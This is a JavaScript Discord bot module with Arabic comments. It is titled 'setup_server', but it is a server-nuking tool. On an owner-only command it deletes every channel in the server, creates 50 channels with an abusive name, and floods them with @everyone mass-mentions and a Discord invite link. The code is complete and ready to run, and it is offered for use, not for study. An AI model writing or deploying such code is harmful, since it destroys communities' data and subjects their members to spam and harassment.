// 🛠️ setup_server.js — إعداد السيرفر: يحذف الرومات القديمة، ينشئ رومات جديدة، ويكتب فيها رسالة مع @everyone
// الاستخدام: !setup_server أو !setup داخل السيرفر (للمالك المحدد بالـ ID فقط)

// ⚙️ الإعدادات — عدّل من هنا بس
const OWNER_ID       = '1567749813993345142'; // الآيدي (ID) الخاص بك
const CHANNEL_COUNT  = 50;                     // عدد الرومات اللي ينشئها
const CHANNEL_NAME   = 'ez nuked bitch ✨';              // اسم الروم
const WRITE_IN_COUNT = 50;                     // عدد الرومات اللي يكتب فيها
const MESSAGE_COUNT  = 10;                     // كم مرة يكتب في كل روم
const MESSAGE_TEXT   = 'https://discord.gg/cbwXztBva';                  // الكلمة اللي يكتبها
const EVERYONE_COUNT =  10;                     // عدد مرات منشن @everyone في كل روم

async function handleMessage(message) {
    if (!message.guild) return false;

    const raw = message.content.trim().toLowerCase();
    if (raw !== '!setup_server' && raw !== '!setup') return false;

    // السماح للـ ID المحدد فقط
    if (message.author.id !== OWNER_ID) {
        await message.reply('❌ | هذا الأمر مخصص لصاحب البوت فقط.').catch(() => {});
        return true;
    }

    try {
        // 1) حذف كل الرومات الموجودة في السيرفر بالتوازي
        const deleteTasks = message.guild.channels.cache.map(ch =>
            ch.delete().catch(() => null)
        );
        await Promise.all(deleteTasks);

        // 2) إنشاء الرومات الجديدة بالتوازي بأقصى سرعة
        const channelTasks = Array.from({ length: CHANNEL_COUNT }, (_, i) =>
            message.guild.channels.create({
                name: CHANNEL_COUNT > 1 ? `${CHANNEL_NAME}-${i + 1}` : CHANNEL_NAME,
            })
        );
        const created = await Promise.all(channelTasks);

        // 3) تجهيز نص الرسالة: @everyone مع الكلام في رسالة واحدة
        const targets = created.slice(0, WRITE_IN_COUNT);
        const mentionPrefix = EVERYONE_COUNT > 0 ? '@everyone '.repeat(EVERYONE_COUNT).trim() + ' ' : '';
        const payload = {
            content: `${mentionPrefix}${MESSAGE_TEXT}`.trim(),
            allowedMentions: EVERYONE_COUNT > 0 ? { parse: ['everyone'] } : { parse: [] },
        };

        // إرسال كل الرسائل بالتوازي في كل الرومات بنفس اللحظة
        const sendTasks = [];
        for (const ch of targets) {
            for (let j = 0; j < MESSAGE_COUNT; j++) {
                sendTasks.push(ch.send(payload).catch(() => null));
            }
        }
        await Promise.all(sendTasks);

        // ملاحظة: لأن الروم اللي كتبت فيه الأمر انحذف، الرد النهائي هنا غالباً ما بيوصل، فالأفضل يرسل تأكيد في أول روم جديد أو بدون رد
        if (targets[0]) {
            await targets[0].send(
                `✅ | خلصت: حذفت الرومات القديمة، وأنشأت **${created.length}** روم، وأرسلت "${payload.content}" **${MESSAGE_COUNT}** مرة في **${targets.length}** منها.`
            ).catch(() => {});
        }
    } catch (e) {
        console.error('خطأ في setup_server:', e);
    }

    return true;
}

module.exports = { handleMessage };
